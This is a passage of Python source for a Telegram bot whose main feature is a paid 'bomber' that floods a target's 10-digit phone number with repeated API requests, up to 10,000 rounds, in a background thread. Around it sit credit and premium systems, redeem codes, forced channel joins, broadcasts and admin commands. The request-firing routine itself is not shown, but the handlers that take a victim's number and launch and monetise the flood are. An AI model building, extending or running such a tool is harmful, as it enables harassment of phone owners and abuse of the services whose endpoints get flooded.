        exp_txt = "LIFETIME" if exp == -1 else datetime.fromtimestamp(exp).strftime("%Y-%m-%d %H:%M")
        lines.append(f"{idx}. <code>{u['user_id']}</code> ({uname}) — <code>{exp_txt}</code>")
    return format_modern_msg(f"PREMIUM LIST ({len(rows)})", "", lines, use_quote=True)


def build_active_redeems_box():
    rows = list_active_redeem_codes()
    if not rows:
        return format_modern_msg("ACTIVE REDEEM CODES", "", ["❌ No active codes."], use_quote=True)
    lines = [f"🎟 <code>{html.escape(r['code'])}</code> — <b>{r['credits']}c</b> ({r['uses_left']}/{r['max_uses']})" for r in rows[:30]]
    return format_modern_msg(f"ACTIVE REDEEM CODES ({len(rows)})", "", lines, use_quote=True)


def build_fj_list_box():
    rows = get_force_joins()
    if not rows:
        return format_modern_msg("FORCE JOIN LIST", "", ["❌ No active Force Join."], use_quote=True)
    lines = [f"{i}. <b>{html.escape(r['title'])}</b>\n   🆔 <code>{html.escape(r['channel_id'])}</code>\n   🔗 {html.escape(r['link'])}" for i, r in enumerate(rows, 1)]
    return format_modern_msg(f"ACTIVE FORCE JOINS ({len(rows)})", "", lines, use_quote=True)


# ==================== TEXT ROUTER ====================
@bot.message_handler(content_types=["text"])
def handle_text(message):
    if message.chat.type == "channel":
        return
    chat_id = message.chat.id
    user = message.from_user
    uid = user.id
    text = (message.text or "").strip()
    if message.chat.type in ("group", "supergroup"):
        if not is_group_allowed(chat_id):
            return
    register_or_update_user(uid, user.username, user.first_name)
    if message.chat.type == "private" and not check_all_force_joins(uid):
        send_force_join_prompt(chat_id, animate=True)
        return
    process_referral_reward(uid)
    state = get_state(chat_id)

    if state and state.startswith("ADM_"):
        if not is_owner(uid):
            pop_state(chat_id)
            return
        if state == "ADM_SET_PREM":
            parts = text.split()
            if len(parts) < 2 or not parts[0].isdigit() or not parts[1].lstrip("-").isdigit():
                safe_send_message(chat_id, format_modern_msg("FAILED", "", ["❌ Send: <code>USER_ID DAYS</code>"], use_quote=True), reply_markup=get_admin_cancel_kb(1))
                return
            pop_state(chat_id)
            tid, days = int(parts[0]), int(parts[1])
            set_premium(tid, days)
            dur = "LIFETIME" if days <= 0 else f"{days} Day(s)"
            trigger_reaction_4s(chat_id, message.message_id, "🎉")
            safe_send_message(chat_id, format_modern_msg("PREMIUM GRANTED ✅", "", [f"🆔 <code>{tid}</code>", f"💎 <b>{dur}</b>"], use_quote=True), reply_markup=get_admin_back_kb(1))
            return
        if state == "ADM_REM_PREM":
            if not text.isdigit():
                return
            pop_state(chat_id)
            tid = int(text)
            remove_premium(tid)
            safe_send_message(chat_id, format_modern_msg("PREMIUM REMOVED ✅", "", [f"✅ <code>{tid}</code>"], use_quote=True), reply_markup=get_admin_back_kb(1))
            return
        if state == "ADM_ADD_CREDIT":
            parts = text.split()
            if len(parts) < 2 or not parts[0].isdigit() or not parts[1].isdigit():
                return
            pop_state(chat_id)
            tid, amt = int(parts[0]), int(parts[1])
            new_bal = adjust_credits(tid, amt)
            safe_send_message(chat_id, format_modern_msg("CREDITS ADDED ✅", "", [f"🆔 <code>{tid}</code>", f"🪙 <b>+{amt}</b>", f"💰 <b>{new_bal}</b>"], use_quote=True), reply_markup=get_admin_back_kb(1))
            safe_send_message(tid, format_modern_msg("COINS CREDITED!", "", [f"🪙 <b>+{amt} Credits</b>", f"💰 <b>{new_bal}</b>"], use_quote=True))
            return
        if state == "ADM_DEDUCT_CREDIT":
            parts = text.split()
            if len(parts) < 2 or not parts[0].isdigit() or not parts[1].isdigit():
                return
            pop_state(chat_id)
            tid, amt = int(parts[0]), int(parts[1])
            new_bal = adjust_credits(tid, -amt)
            safe_send_message(chat_id, format_modern_msg("CREDITS DEDUCTED ✅", "", [f"🆔 <code>{tid}</code>", f"💸 <b>-{amt}</b>", f"💰 <b>{new_bal}</b>"], use_quote=True), reply_markup=get_admin_back_kb(1))
            return
        if state == "ADM_GEN_REDEEM":
            parts = text.split()
            if len(parts) < 2 or not parts[0].isdigit() or not parts[1].isdigit() or int(parts[0]) <= 0 or int(parts[1]) <= 0:
                return
            pop_state(chat_id)
            cr, uses = int(parts[0]), int(parts[1])
            code = create_redeem_code(cr, uses)
            kb = InlineKeyboardMarkup()
            kb.row(make_btn("📋  Copy Code", style="success", copy_text=code))
            kb.row(make_btn("⚙️ Admin Panel", style="primary", callback_data="adm_panel_1"))
            safe_send_message(chat_id, format_modern_msg("REDEEM CREATED ✅", f"<code>{html.escape(code)}</code>", [f"🪙 <b>{cr} Credits</b>", f"👥 <b>{uses} uses</b>"], use_quote=True), reply_markup=kb)
            return
        if state == "ADM_BROADCAST":
            pop_state(chat_id)
            users = _all_users()
            st = safe_send_message(chat_id, f"📢 Sending to {len(users)}...")
            sent = 0
            for u in users:
                try:
                    bot.send_message(u, text)
                    sent += 1
                except:
                    pass
                time.sleep(0.04)
            if st:
                safe_edit_or_send(chat_id, st.message_id, f"✅ Sent to {sent} users")
            return
        if state == "ADM_ADD_ADMIN":
            if not text.isdigit():
                return
            pop_state(chat_id)
            new_adm = int(text)
            cfg = load_config()
            if new_adm not in cfg["admin_ids"]:
                cfg["admin_ids"].append(new_adm)
                save_config(cfg)
            safe_send_message(chat_id, format_modern_msg("ADMIN ADDED ✅", "", [f"👑 <code>{new_adm}</code>"], use_quote=True), reply_markup=get_admin_back_kb(2))
            return
        if state == "ADM_REM_ADMIN":
            if not text.isdigit():
                return
            pop_state(chat_id)
            tid = int(text)
            if tid == cfg_owner_id():
                return
            cfg = load_config()
            if tid in cfg["admin_ids"]:
                cfg["admin_ids"].remove(tid)
                save_config(cfg)
            safe_send_message(chat_id, format_modern_msg("ADMIN REMOVED ✅", "", [f"✅ <code>{tid}</code>"], use_quote=True), reply_markup=get_admin_back_kb(2))
            return
        if state == "ADM_SET_FJ":
            parts = text.split(maxsplit=2)
            if len(parts) < 3:
                return
            pop_state(chat_id)
            ch_id, link, title = parts[0].strip(), parts[1].strip(), parts[2].strip()
            if not link.startswith("http"):
                link = f"https://t.me/{link.lstrip('@')}"
            add_force_join(ch_id, link, title)
            safe_send_message(chat_id, format_modern_msg("FORCE JOIN ADDED ✅", "", [f"📌 <b>{html.escape(title)}</b>", f"🆔 <code>{html.escape(ch_id)}</code>"], use_quote=True), reply_markup=get_admin_back_kb(2))
            return
        if state == "ADM_DEL_FJ":
            pop_state(chat_id)
            res = delete_force_join(text.strip())
            if not res:
                return
            msg = "✅ Deleted ALL!" if res == "ALL" else f"🗑 Removed <b>{html.escape(res['title'])}</b>"
            safe_send_message(chat_id, format_modern_msg("FORCE JOIN DELETED ✅", "", [msg], use_quote=True), reply_markup=get_admin_back_kb(2))
            return

    if state == "STATE_BOMB_NUM":
        num = re.sub(r"\D", "", text)
        if len(num) != 10:
            safe_send_message(chat_id, format_modern_msg("INVALID NUMBER", "", ["❌ Enter valid 10-digit number."], use_quote=True), reply_markup=cancel_kb())
            return
        set_state(chat_id, "STATE_BOMB_QTY")
        BOMBER_TEMP[chat_id] = {"phone": num}
        box = format_modern_msg("QUANTITY", f"<i>Target: <code>{num}</code></i>", [
            "🔢 <b>Enter number of rounds</b>",
            "💡 <b>Example:</b>  <code>10</code>",
            "━━━━━━━━━━━━━━━━━━━━",
            f"💣 <b>APIs per round:</b>  <code>{NUM_APIS}</code>",
            f"🪙 <b>Cost per round:</b>  <code>1 Credit</code>",
            f"💰 <b>Your Credits:</b>  <code>{get_credits(uid)}</code>",
        ], "SEND QUANTITY NOW", use_quote=True)
        safe_send_message(chat_id, box, reply_markup=cancel_kb())
        return

    if state == "STATE_BOMB_QTY":
        temp = BOMBER_TEMP.get(chat_id, {})
        phone = temp.get("phone")
        if not phone:
            pop_state(chat_id)
            return
        if not text.isdigit() or int(text) < 1 or int(text) > 10000:
            safe_send_message(chat_id, format_modern_msg("INVALID QUANTITY", "", ["❌ Send number between 1-10000."], use_quote=True), reply_markup=cancel_kb())
            return
        qty = int(text)
        is_free = is_admin(uid) or is_premium(uid)
        if not is_free and get_credits(uid) < qty:
            pop_state(chat_id)
            BOMBER_TEMP.pop(chat_id, None)
            safe_send_message(chat_id, format_modern_msg("INSUFFICIENT CREDITS", "", [
                f"🪙 <b>Required:</b>  {qty} Credits",
                f"🧁 <b>Balance:</b>  {get_credits(uid)} Credits",
                "━━━━━━━━━━━━━━━━━━━━",
                "💡 Reduce quantity or earn credits via referrals.",
            ], use_quote=True))
            return
        pop_state(chat_id)
        BOMBER_TEMP.pop(chat_id, None)
        loading = safe_send_message(chat_id, "⚡ <b>INITIALIZING BOMBER...</b>")
        trigger_reaction_4s(chat_id, message.message_id, "💣")
        if loading:
            stop_kb = stop_bomb_kb()
            edit_ui(chat_id, loading.message_id, (
                f"💣 <b>{sc('BOMBING STARTED')}</b>\n"
                f"{DIVIDER}\n"
                f"📱 <b>Target:</b>  <code>{phone}</code>\n"
                f"🔢 <b>Rounds:</b>  {qty}\n"
                f"📊 {progress_bar(0, 100)}\n\n"
                f"{powered_by_line()}"
            ), reply_markup=stop_kb)
            stop_ev = threading.Event()
            BOMBER_ACTIVE[chat_id] = {"stop": stop_ev, "rounds_done": 0}
            threading.Thread(
                target=run_bomber,
                args=(chat_id, uid, phone, qty, loading.message_id, BOMBER_ACTIVE[chat_id]),
                daemon=True
            ).start()
        return

    if state == "STATE_REDEEM":
        pop_state(chat_id)
        ok, res = redeem_code_for_user(uid, text)
        if ok:
            cr, new_bal, _ = res
            trigger_reaction_4s(chat_id, message.message_id, "🎉")
            box = format_modern_msg("CODE REDEEMED ✅", "", [
                f"🎁 <b>Credited:</b>  +{cr} Credits",
                f"💰 <b>Balance:</b>  <b>{new_bal} Credits</b>",
            ], use_quote=True)
            kb = InlineKeyboardMarkup()
            kb.row(make_btn("🏠  Main Menu", style="primary", callback_data="act_main_menu"))
            safe_send_message(chat_id, box, reply_markup=kb)
        else:
            safe_send_message(chat_id, format_modern_msg("REDEEM FAILED", "", [f"❌ {html.escape(str(res))}"], use_quote=True), reply_markup=cancel_kb())
        return

    if not state:
        stream_dashboard(chat_id, user)


def _all_users():
    with DB_LOCK:
        conn = get_db_conn()
        c = conn.cursor()
        c.execute("SELECT user_id FROM users")
        users = [r[0] for r in c.fetchall()]
        conn.close()
        return users


# ==================== SLASH COMMANDS ====================
@bot.message_handler(commands=["admincommands"])
def cmd_admincommands(message):
    if not is_admin(message.from_user.id):
        return
    trigger_reaction_4s(message.chat.id, message.message_id, "👑")
    txt = (
        f"👑 <b>{sc('ADMIN COMMANDS')}</b>\n{DIVIDER}\n\n"
        f"<code>/stats</code> — Bot Stats\n"
        f"<code>/users</code> — Users List\n"
        f"<code>/setpremium [ID] [Days]</code>\n"
        f"<code>/removepremium [ID]</code>\n"
        f"<code>/premiumusers</code>\n"
        f"<code>/addcredit [ID] [Amt]</code>\n"
        f"<code>/deductcredit [ID] [Amt]</code>\n"
        f"<code>/gencode [Credits] [Uses]</code>\n"
        f"<code>/broadcast [Msg]</code>\n\n"
        f"<code>/allowgroup [Group_ID]</code>\n"
        f"<code>/removegroup [Group_ID]</code>\n"
        f"<code>/listgroups</code>\n\n"
        f"<code>/addadmin [ID]</code> / <code>/removeadmin [ID]</code>\n"
        f"<code>/setfj [ID] [Link] [Title]</code> / <code>/delfj</code> / <code>/allfj</code>\n"
        f"\n{DIVIDER}\n{powered_by_line()}"
    )
    kb = get_admin_panel_kb(1) if is_owner(message.from_user.id) else None
    safe_send_message(message.chat.id, txt, reply_markup=kb)


@bot.message_handler(commands=["allowgroup"])
def cmd_allowgroup(message):
    if not is_admin(message.from_user.id):
        return
    a = message.text.split()
    if len(a) < 2:
        return
    try:
        gid = int(a[1])
    except:
        return
    cfg = load_config()
    if gid not in cfg["allowed_groups"]:
        cfg["allowed_groups"].append(gid)
        save_config(cfg)
    safe_send_message(message.chat.id, f"✅ Group <code>{gid}</code> allowed!", parse_mode="HTML")


@bot.message_handler(commands=["removegroup"])
def cmd_removegroup(message):
    if not is_admin(message.from_user.id):
        return
    a = message.text.split()
    if len(a) < 2:
        return
    try:
        gid = int(a[1])
    except:
        return
    cfg = load_config()
    if gid in cfg["allowed_groups"]:
        cfg["allowed_groups"].remove(gid)
        save_config(cfg)
    safe_send_message(message.chat.id, f"✅ Group <code>{gid}</code> removed!", parse_mode="HTML")


@bot.message_handler(commands=["listgroups"])
def cmd_listgroups(message):
    if not is_admin(message.from_user.id):
        return
    groups = cfg_allowed_groups()
    if not groups:
        safe_send_message(message.chat.id, "❌ No allowed groups.")
        return
    txt = "📋 <b>Allowed Groups:</b>\n\n" + "\n".join(f"• <code>{g}</code>" for g in groups)
    safe_send_message(message.chat.id, txt, parse_mode="HTML")


@bot.message_handler(commands=["admin"])
def cmd_admin_panel(message):
    if not is_owner(message.from_user.id):
        return
    pop_state(message.chat.id)
    trigger_reaction_4s(message.chat.id, message.message_id, "👑")
    box = format_modern_msg("OWNER PANEL (1/2)", "<i>Full bot control panel</i>", [owner_footer_line()])
    safe_send_message(message.chat.id, box, reply_markup=get_admin_panel_kb(1))


@bot.message_handler(commands=["stats"])
def cmd_stats(message):
    if not is_admin(message.from_user.id):
        return
    safe_send_message(message.chat.id, build_stats_box())


@bot.message_handler(commands=["users"])
def cmd_users(message):
    if not is_admin(message.from_user.id):
        return
    safe_send_message(message.chat.id, build_users_list_box())


@bot.message_handler(commands=["premiumusers"])
def cmd_premusers(message):
    if not is_admin(message.from_user.id):
        return
    safe_send_message(message.chat.id, build_premium_list_box())


@bot.message_handler(commands=["allfj"])
def cmd_allfj(message):
    if not is_admin(message.from_user.id):
        return
    safe_send_message(message.chat.id, build_fj_list_box())


@bot.message_handler(commands=["setpremium"])
def cmd_setpremium(message):
    if not is_admin(message.from_user.id):
        return
    a = message.text.split()
    if len(a) < 3 or not a[1].isdigit() or not a[2].lstrip("-").isdigit():
        return
    set_premium(int(a[1]), int(a[2]))
    dur = "LIFETIME" if int(a[2]) <= 0 else f"{a[2]}d"
    safe_send_message(message.chat.id, f"✅ Premium {a[1]} → {dur}")


@bot.message_handler(commands=["removepremium"])
def cmd_removepremium(message):
    if not is_admin(message.from_user.id):
        return
    a = message.text.split()
    if len(a) < 2 or not a[1].isdigit():
        return
    remove_premium(int(a[1]))
    safe_send_message(message.chat.id, f"✅ Premium removed from {a[1]}")


@bot.message_handler(commands=["addcredit"])
def cmd_addcredit(message):
    if not is_admin(message.from_user.id):
        return
    a = message.text.split()
    if len(a) < 3 or not a[1].isdigit() or not a[2].isdigit():
        return
    tid, amt = int(a[1]), int(a[2])
    new_bal = adjust_credits(tid, amt)
    safe_send_message(message.chat.id, f"✅ +{amt} → {tid} (balance: {new_bal})")


@bot.message_handler(commands=["deductcredit"])
def cmd_deductcredit(message):
    if not is_admin(message.from_user.id):
        return
    a = message.text.split()
    if len(a) < 3 or not a[1].isdigit() or not a[2].isdigit():
        return
    tid, amt = int(a[1]), int(a[2])
    new_bal = adjust_credits(tid, -amt)
    safe_send_message(message.chat.id, f"✅ -{amt} → {tid} (balance: {new_bal})")


@bot.message_handler(commands=["gencode"])
def cmd_gencode(message):
    if not is_admin(message.from_user.id):
        return
    a = message.text.split()
    if len(a) == 3 and a[1].isdigit() and a[2].isdigit():
        cr, uses = int(a[1]), int(a[2])
        custom = None
    elif len(a) >= 4 and a[2].isdigit() and a[3].isdigit():
        custom = a[1]
        cr, uses = int(a[2]), int(a[3])
    else:
        return
    code = create_redeem_code(cr, uses, custom_code=custom)
    kb = InlineKeyboardMarkup()
    kb.row(make_btn("📋  Copy Code", style="success", copy_text=code))
    safe_send_message(message.chat.id, format_modern_msg("CODE GENERATED ✅", f"<code>{html.escape(code)}</code>", [f"🪙 {cr} Credits", f"👥 {uses} uses"], use_quote=True), reply_markup=kb)


@bot.message_handler(commands=["broadcast"])
def cmd_broadcast(message):
    if not is_admin(message.from_user.id):
        return
    txt = message.text.replace("/broadcast", "").strip()
    if not txt:
        return
    users = _all_users()
    st = safe_send_message(message.chat.id, f"📢 Sending to {len(users)}...")
    sent = 0
    for u in users:
        try:
            bot.send_message(u, txt)
            sent += 1
        except:
            pass
        time.sleep(0.04)
    if st:
        safe_edit_or_send(message.chat.id, st.message_id, f"✅ Sent to {sent} users")


@bot.message_handler(commands=["addadmin"])
def cmd_addadmin(message):
    if message.from_user.id != cfg_owner_id():
        return
    a = message.text.split()
    if len(a) < 2 or not a[1].isdigit():
        return
    cfg = load_config()
    if int(a[1]) not in cfg["admin_ids"]:
        cfg["admin_ids"].append(int(a[1]))
        save_config(cfg)
    safe_send_message(message.chat.id, f"✅ {a[1]} is now admin")


@bot.message_handler(commands=["removeadmin"])
def cmd_removeadmin(message):
    if message.from_user.id != cfg_owner_id():
        return
    a = message.text.split()
    if len(a) < 2 or not a[1].isdigit():
        return
    if int(a[1]) == cfg_owner_id():
        return
    cfg = load_config()
    if int(a[1]) in cfg["admin_ids"]:
        cfg["admin_ids"].remove(int(a[1]))
        save_config(cfg)
    safe_send_message(message.chat.id, f"✅ {a[1]} removed")


@bot.message_handler(commands=["setfj"])
def cmd_setfj(message):
    if not is_admin(message.from_user.id):
        return
    parts = message.text.split(maxsplit=3)
    if len(parts) < 4:
        return
    ch_id, link, title = parts[1], parts[2], parts[3]
    if not link.startswith("http"):
        link = f"https://t.me/{link.lstrip('@')}"
    add_force_join(ch_id, link, title)
    safe_send_message(message.chat.id, "✅ Force Join added")


@bot.message_handler(commands=["delfj"])
def cmd_delfj(message):
    if not is_admin(message.from_user.id):
        return
    parts = message.text.split(maxsplit=1)
    if len(parts) < 2:
        safe_send_message(message.chat.id, build_fj_list_box())
        return
    res = delete_force_join(parts[1].strip())
    if res:
        safe_send_message(message.chat.id, f"✅ Deleted: {res if res=='ALL' else res['title']}")


# ==================== FLASK + RUNNER ====================
app = Flask(__name__)


@app.route("/", methods=["GET"])
@app.route("/health", methods=["GET"])
def health_check():
    return jsonify({"status": "ok", "bot": cfg_bot_name(), "mode": "webhook" if IS_VERCEL else "polling"})


@app.route(f"/webhook/{BOT_TOKEN}", methods=["POST"])
def webhook():
    try:
        update_data = request.get_json(force=True)
        update = Update.de_json(update_data, bot)
        bot.process_new_updates([update])
        return "OK", 200
    except Exception as e:
        print(f"[WEBHOOK ERROR] {e}")
        return "ERROR", 500


if __name__ == "__main__":
    if IS_VERCEL:
        print("🌐 Vercel mode active")
    else:
        port = int(os.environ.get("PORT", 5000))
        print(f"🌐 Health server on port {port}...")
        def run_flask():
            app.run(host="0.0.0.0", port=port, debug=False, use_reloader=False)
        threading.Thread(target=run_flask, daemon=True).start()
        time.sleep(2)
        print(f"🚀 {cfg_bot_name()} starting in Polling mode...")
        try:
            bot.remove_webhook()
            time.sleep(2)
        except:
            pass
        while True:
            try:
                bot.infinity_polling(timeout=30, long_polling_timeout=25, skip_pending=True)
            except Exception as e:
                print(f"[POLLING ERROR] {e} — restarting in 3s...")
                time.sleep(3)
